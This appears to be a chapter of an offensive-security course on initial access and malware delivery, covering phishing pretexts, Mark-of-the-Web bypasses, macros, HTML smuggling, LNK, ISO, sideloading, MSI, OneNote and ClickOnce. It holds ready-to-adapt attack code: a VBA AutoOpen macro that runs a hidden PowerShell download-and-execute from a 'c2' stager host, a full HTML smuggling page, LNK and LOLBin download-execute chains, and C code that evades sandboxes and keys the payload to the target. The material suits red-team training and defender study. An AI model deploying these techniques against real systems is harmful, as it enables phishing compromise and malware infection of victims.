# 20 - Initial Access & Delivery

Getting code execution on a target is the first step. This chapter covers common delivery mechanisms - how the payload gets from the attacker to the victim's machine and executes.

## Phishing

The most common initial access vector. A convincing email tricks the user into opening a malicious attachment or clicking a link.

### Phishing Types

**Spearphishing Attachment:** Targeted email with a malicious file attached (document, LNK, ISO, etc.)

**Spearphishing Link:** Email with a link to a malicious website that delivers the payload (drive-by download, credential harvesting, HTML smuggling).

**Spearphishing via Service:** Message through LinkedIn, Teams, Slack, etc. instead of email. Bypasses email security gateways.

### Pretexts

The email needs a reason for the user to open the file:

```
- Invoice/purchase order from a vendor
- Resume/CV (targeting HR departments)
- Shared document notification (OneDrive, Google Drive)
- IT support update or security alert
- Legal notice or compliance document
- Meeting agenda or project update
```

The pretext determines the file type - an "invoice" as a `.exe` is suspicious; as a `.docx` or `.pdf` is expected.

## Mark of the Web (MotW)

Windows tags files downloaded from the internet with a Zone Identifier in an NTFS alternate data stream:

```
file.docx:Zone.Identifier:
  [ZoneTransfer]
  ZoneId=3          ← 3 = Internet
  ReferrerUrl=https://...
  HostUrl=https://...
```

MotW triggers additional security checks:
- Office opens documents in Protected View (macros disabled)
- SmartScreen scans the file
- AMSI scans the content
- Some executable types are blocked

### MotW Bypass History

Attackers continuously find ways to deliver files without MotW:

**ISO/IMG files (patched late 2022):** When a user mounted an ISO, files inside it didn't inherit the MotW from the ISO. Fixed by Microsoft - inner files now inherit MotW.

**ZIP with nested containers:** Some archivers didn't propagate MotW to extracted files. 7-Zip added MotW propagation in v22.0.

**LNK files:** Shortcut files with specific attribute combinations could bypass MotW-triggered warnings.

**Office documents from WebDAV/UNC paths:** Documents opened from network shares (\\server\share\doc.docx) sometimes didn't get MotW.

Each bypass gets patched, and new ones are found - it's a constant cycle.

## Macro-Based Delivery

### Classic Approach (Pre-2022)

Word/Excel document with a VBA macro that downloads and runs the payload:

```vba
Sub AutoOpen()
    Dim wsh As Object
    Set wsh = CreateObject("WScript.Shell")
    
    ' Download payload
    wsh.Run "powershell -w hidden -c ""IEX(New-Object Net.WebClient).DownloadString('http://c2/stager')""", 0, False
End Sub
```

**AutoOpen** (Word) and **Auto_Open** (Excel) run automatically when the document is opened - but only if the user clicks "Enable Content" to allow macros.

### Modern Mitigations (2022+)

Microsoft now **blocks macros in Office files from the internet** by default. Files with MotW that contain macros show a red banner: "Microsoft has blocked macros from running because the source of this file is untrusted."

There's no "Enable Content" button - macros are hard-blocked.

**Workarounds attackers use:**
- Social engineer the user to save the file locally and re-open it (removes MotW on some systems)
- Deliver via non-email channels that don't set MotW (USB, internal shares)
- Use file types that aren't affected (not Office macros)
- Shift to other delivery mechanisms entirely (LNK, ISO, HTML smuggling)

## HTML Smuggling

JavaScript in a webpage constructs a malicious file client-side and triggers a download. The payload never crosses the network as a file - it's assembled in the browser.

```html
<html>
<body>
<script>
    // Base64-encoded malicious payload
    var payload = "TVqQAAMAAAAEAAAA//8AALgAAAA..."; // base64 of .exe or .iso
    
    // Decode
    var bytes = atob(payload);
    var arrayBuffer = new ArrayBuffer(bytes.length);
    var uint8Array = new Uint8Array(arrayBuffer);
    for (var i = 0; i < bytes.length; i++) {
        uint8Array[i] = bytes.charCodeAt(i);
    }
    
    // Create blob and trigger download
    var blob = new Blob([uint8Array], {type: 'application/octet-stream'});
    var url = URL.createObjectURL(blob);
    
    var a = document.createElement('a');
    a.href = url;
    a.download = 'Invoice_2024.iso';
    document.body.appendChild(a);
    a.click();
</script>
</body>
</html>
```

**Why it works:**
- Email security sees an HTML attachment or a link to a webpage - not a malicious binary
- The browser constructs the file locally - no malware file transits the network
- Web proxies see a page download, not malware
- The constructed file does get MotW, but if it's an ISO/container, the inner payload might bypass it

**Detection:** Unusual HTML/JS behavior, `blob:` URLs, large base64 strings in scripts.

## LNK Files

Windows shortcuts (.lnk) can execute arbitrary commands when opened:

```
Shortcut Properties:
  Target: C:\Windows\System32\cmd.exe /c powershell -w hidden -ep bypass -c "IEX(...)"
  Icon: %SystemRoot%\System32\shell32.dll,1  (looks like a PDF icon)
  Start in: C:\Windows\System32
```

The user sees a file with a PDF or Word icon. Double-clicking runs the command in the Target field.

### Limitations

- Target field has a ~260 character limit in the GUI (but can be longer programmatically)
- LNK metadata can contain the creator's machine name and MAC address (operational security risk)
- SmartScreen checks LNK files from the internet

### Payload Delivery via LNK

```
LNK → cmd.exe → powershell → download and execute payload
LNK → mshta.exe → HTA file (inline or remote)
LNK → rundll32.exe → JavaScript via "javascript:" protocol
LNK → certutil.exe → download encoded payload → decode → execute
```

## ISO/IMG Containers

ISO and IMG files are disk image formats. When double-clicked on Windows 10/11, they auto-mount as a virtual drive:

```
User double-clicks Invoice.iso
  → Windows mounts it as D:\
  → Inside: payload.exe, decoy.pdf, autorun files
  → User sees the mounted drive and opens files inside
```

### Why Attackers Used Them

Pre-patch, files inside ISOs didn't have MotW - they bypassed Protected View, SmartScreen, and macro blocking. Microsoft patched this in late 2022 (inner files now inherit MotW), but ISOs are still used because:
- They can contain any file type
- They look legitimate (software distributions come as ISOs)
- They can be combined with LNK files inside for the execution trigger

### Typical ISO Payload Structure

<div class="diagram"><div class="diagram-cap">Typical ISO payload</div><ul class="tree"><li><span class="t">Invoice.iso</span> <span class="d">mounted as D:\</span><ul><li><span class="t hl">Invoice.lnk</span> <span class="d">visible, disguised with a PDF icon</span></li><li><span class="t">payload.dll</span> <span class="d">hidden</span></li><li><span class="t">legitimate.pdf</span> <span class="d">decoy, opens after the payload runs</span></li></ul></li></ul><p style="font-size:12.5px;color:var(--muted);margin-top:8px">.lnk target: <code>rundll32.exe payload.dll,DllMain</code></p></div>

User sees "Invoice.lnk" (which looks like "Invoice.pdf" due to the icon). Clicking it loads the hidden DLL.

## DLL Sideloading

Abuse legitimate signed applications that load DLLs from their directory:

<div class="diagram"><div class="diagram-cap">DLL sideloading via a signed app</div><ul class="tree"><li><span class="t">Delivery package</span><ul><li><span class="t">legitimate_app.exe</span> <span class="d">signed by Microsoft / Adobe / …</span></li><li><span class="t hl">malicious.dll</span> <span class="d">named to match what the app looks for</span></li><li><span class="t">config / data files</span> <span class="d">if the app needs them</span></li></ul></li></ul><ol style="font-size:14px;color:var(--body);margin:10px 0 0 1.2em;line-height:1.6"><li>App runs; loader processes the import table</li><li>App needs <code>helper.dll</code> &rarr; checks its own directory first</li><li>Finds the planted <code>malicious.dll</code> (as <code>helper.dll</code>) and loads it</li><li><code>DllMain</code> executes &rarr; payload runs</li></ol></div>

**Advantages:**
- The running process is a signed, trusted application
- EDR sees a legitimate process (not `powershell.exe` or `cmd.exe`)
- Process reputation is high - less scrutiny
- Works on systems with application whitelisting (the app is allowed)

### Finding Sideloadable Applications

1. Run Process Monitor (ProcMon) with filter: `Operation = LoadImage, Path ends with .dll`
2. Look for DLL loads from the application's directory
3. Create a DLL with the same name that exports the expected functions
4. Test - if the application runs and your DllMain fires, it's sideloadable

Common sideloading targets:
- OneDrive updater
- Microsoft Teams updater
- Various OEM utilities
- Portable applications
- Signed tools from SysInternals

## MSI Packages

Windows Installer packages (.msi) can execute arbitrary code during installation:

```
msi_payload.msi:
  - Custom Action: Execute command/DLL during install
  - Can run with elevated privileges (if install requires admin)
  - Installed via: msiexec /i payload.msi /quiet
```

**Social engineering angle:** "Please install this update" with an MSI that contains a beacon.

MSI files can be built with WiX Toolset or by modifying existing MSI packages with tools like ORCA.

## OneNote Abuse (2023)

After Microsoft blocked Office macros, attackers shifted to OneNote files (.one):

<div class="diagram"><div class="diagram-cap">OneNote lure (.one)</div><ul class="tree"><li><span class="t">malicious.one</span><ul><li><span class="t">Visible</span> <span class="d">"Click here to view document" button graphic</span></li><li><span class="t hl">Hidden behind it</span> <span class="d">embedded .hta or .bat</span></li></ul></li></ul><p style="font-size:13px;color:var(--muted);margin-top:8px">The user clicks the “button” and actually clicks the embedded file, which executes.</p></div>

OneNote files could embed any file type and execute it when clicked. Microsoft patched this in 2023 by blocking execution of embedded scripts, but the technique demonstrated how attackers pivot to whatever file format isn't yet hardened.

## ClickOnce

.NET deployment technology that installs and runs applications from a URL:

```
User clicks link → .application file downloaded → ClickOnce installs and runs the .NET app
```

ClickOnce apps:
- Run in a partial-trust sandbox (but can request full trust)
- Can be code-signed to look legitimate
- Install without admin privileges
- Auto-update from the server

Attackers create malicious .NET applications and distribute them via ClickOnce. The user just clicks a link, and the application installs and runs.

## Execution Guardrails

Ensure payloads only execute on the intended target, not in sandboxes or analyst VMs:

```c
// Check hostname
char hostname[256];
GetComputerNameA(hostname, &len);
if (strcmp(hostname, "TARGET-WS01") != 0) exit(0);

// Check domain
char domain[256];
GetEnvironmentVariableA("USERDOMAIN", domain, sizeof(domain));
if (strcmp(domain, "CORPNET") != 0) exit(0);

// Check for VM artifacts
if (FileExists("C:\\Windows\\System32\\vmtoolsd.exe")) exit(0);  // VMware
if (FileExists("C:\\Windows\\System32\\VBoxService.exe")) exit(0); // VirtualBox

// Time-based (sleep and check if accelerated)
DWORD t1 = GetTickCount();
Sleep(10000);
DWORD t2 = GetTickCount();
if ((t2 - t1) < 9000) exit(0);  // Sandbox accelerated the sleep

// Environmental keying - derive decryption key from target-specific data
key = hash(hostname + username + domain);
decrypt(shellcode, key);
// Wrong environment → wrong key → garbage shellcode → crash harmlessly
```

---

## Key Takeaways

1. Phishing remains the primary initial access vector - the pretext and file type must be contextually appropriate
2. MotW triggers security checks on internet-downloaded files - bypasses are found and patched cyclically
3. Microsoft blocked Office macros from the internet in 2022, shifting attackers to LNK, ISO, and HTML smuggling
4. HTML smuggling assembles payloads client-side - no malicious file transits the network
5. DLL sideloading runs payloads through legitimate signed applications, inheriting their process reputation
6. Execution guardrails ensure payloads only run on the intended target, not in sandboxes
7. Delivery mechanisms evolve constantly - what works today gets patched tomorrow

---

[← Previous: 19 - C2 Frameworks & Infrastructure](19-c2-frameworks.md) | [Next: 21 - Post-Exploitation Tradecraft →](21-post-exploitation.md)
